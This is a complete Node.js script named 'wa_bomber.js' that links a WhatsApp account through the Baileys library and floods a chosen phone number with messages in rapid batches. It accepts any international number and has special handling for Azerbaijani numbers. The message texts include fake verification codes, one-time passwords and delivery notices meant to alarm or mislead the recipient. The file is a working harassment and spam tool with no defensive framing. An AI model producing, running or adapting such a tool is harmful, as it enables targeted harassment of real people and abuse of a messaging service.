// language: JavaScript (Node.js), file: wa_bomber.js, target: cross-platform
// Baileys (WebSocket) sender. Accepts any global number in E.164, plus
// Azerbaijani local shorthand (0XX..., XX...). Links via QR once, sends waves.

const {
  makeWASocket,
  useMultiFileAuthState,
  fetchLatestBaileysVersion,
  DisconnectReason,
} = require('@whiskeysockets/baileys');
const qrcode = require('qrcode-terminal');
const pino = require('pino');

// --- config ---------------------------------------------------------------
const RAW_TARGET = process.argv[2];
const COUNT = parseInt(process.argv[3] || '20', 10);

if (!RAW_TARGET) {
  console.error('usage: node wa_bomber.js <number> [count]');
  process.exit(2);
}
const MIN_DELAY_MS = 150;
const MAX_DELAY_MS = 450;
const MAX_MESSAGES_PER_MIN = 240;
const BATCH = 5;

const MESSAGES = [
  () => 'Your verification code is ' + Math.floor(100000 + Math.random() * 900000),
  () => 'Test message ' + Date.now(),
  () => 'Reminder: your order is ready for pickup.',
  () => 'Please confirm your delivery slot.',
  () => 'Your one-time password is ' + Math.floor(100000 + Math.random() * 900000),
];

// --- number normalization (global E.164; AZ shorthand) --------------------
const AZ_CODE = '994';
const AZ_MOBILE_PREFIXES = ['10', '50', '51', '55', '70', '77', '99'];

function normalizeNumber(raw) {
  const s = String(raw).trim();
  let d = s.replace(/\D/g, '');
  if (!d) throw new Error('empty number');

  if (s.startsWith('+')) {
    // explicit international E.164 digits
  } else if (d.startsWith('00')) {
    d = d.slice(2);                       // 00<cc><number> -> <cc><number>
  } else if (d.startsWith(AZ_CODE)) {
    // already 994...
  } else if (d.startsWith('0') && d.length === 10) {
    d = AZ_CODE + d.slice(1);             // 0XX XXXXXXX -> 994XX...
  } else if (d.length === 9) {
    d = AZ_CODE + d;                      // XX XXXXXXX -> 994XX...
  }
  // otherwise: bare international digits (e.g. 905321234567, 447911123456)

  if (d.length < 8 || d.length > 15) {
    throw new Error('E.164 length must be 8-15 digits');
  }
  if (d.startsWith(AZ_CODE)) {
    const rest = d.slice(3);
    if (rest.length !== 9) throw new Error('Azerbaijani number must be 994 + 9 digits');
    if (!AZ_MOBILE_PREFIXES.includes(rest.slice(0, 2))) {
      throw new Error('Azerbaijani mobile prefix must be one of ' + AZ_MOBILE_PREFIXES.join(', '));
    }
  }
  return d;
}

let DIGITS;
try {
  DIGITS = normalizeNumber(RAW_TARGET);
} catch (e) {
  console.error('[x] invalid number:', e.message);
  process.exit(2);
}

// --- pacing state ---------------------------------------------------------
const sentTimes = [];
function pickMessage() {
  const tpl = MESSAGES[Math.floor(Math.random() * MESSAGES.length)];
  return typeof tpl === 'function' ? tpl() : tpl;
}
function randDelay() {
  return MIN_DELAY_MS + Math.random() * (MAX_DELAY_MS - MIN_DELAY_MS);
}
function underRate() {
  const cutoff = Date.now() - 60_000;
  while (sentTimes.length && sentTimes[0] < cutoff) sentTimes.shift();
  return sentTimes.length < MAX_MESSAGES_PER_MIN;
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

let sending = false;

async function run(sock) {
  const chatId = DIGITS + '@s.whatsapp.net';
  console.log(`target: +${DIGITS}  count: ${COUNT}`);

  try {
    const res = await sock.onWhatsApp(DIGITS);
    const hit = Array.isArray(res) ? res.find((r) => r.exists) : null;
    if (!hit) {
      console.error('number is not on WhatsApp');
      process.exit(3);
    }
  } catch (e) {
    console.warn('number check skipped:', e.message);
  }

  let sent = 0;
  for (let i = 0; i < COUNT; i += BATCH) {
    const n = Math.min(BATCH, COUNT - i);
    const wave = [];
    for (let k = 0; k < n; k++) {
      while (!underRate()) await sleep(200);
      const msg = pickMessage();
      sentTimes.push(Date.now());
      wave.push(
        sock.sendMessage(chatId, { text: msg })
          .then(() => { sent++; console.log(`[+] ${sent}/${COUNT}`); })
          .catch((e) => console.log(`[-] send failed: ${e.message}`))
      );
    }
    await Promise.all(wave);
    await sleep(randDelay());
  }
  console.log(`done: ${sent} messages sent`);
  try { await sock.end(); } catch {}
  process.exit(0);
}

async function start() {
  const { state, saveCreds } = await useMultiFileAuthState('./baileys_auth');
  const { version } = await fetchLatestBaileysVersion();
  const sock = makeWASocket({
    version,
    auth: state,
    logger: pino({ level: 'silent' }),
    syncFullHistory: false,
    markOnlineOnConnect: false,
  });

  sock.ev.on('creds.update', saveCreds);

  sock.ev.on('connection.update', (u) => {
    const { connection, lastDisconnect, qr } = u;
    if (qr) {
      console.log('scan with WhatsApp -> Linked Devices:');
      qrcode.generate(qr, { small: true });
    }
    if (connection === 'open') {
      console.log('session linked');
      if (!sending) {
        sending = true;
        run(sock).catch((e) => { console.error(e); process.exit(1); });
      }
    }
    if (connection === 'close') {
      const code = lastDisconnect?.error?.output?.statusCode;
      if (code === DisconnectReason.loggedOut) {
        console.error('logged out; delete ./baileys_auth and relink');
        process.exit(4);
      }
      console.log('connection closed (' + code + '), reconnecting...');
      sending = false;
      setTimeout(() => start().catch((e) => console.error(e)), 2000);
    }
  });
}

start().catch((e) => { console.error(e); process.exit(1); });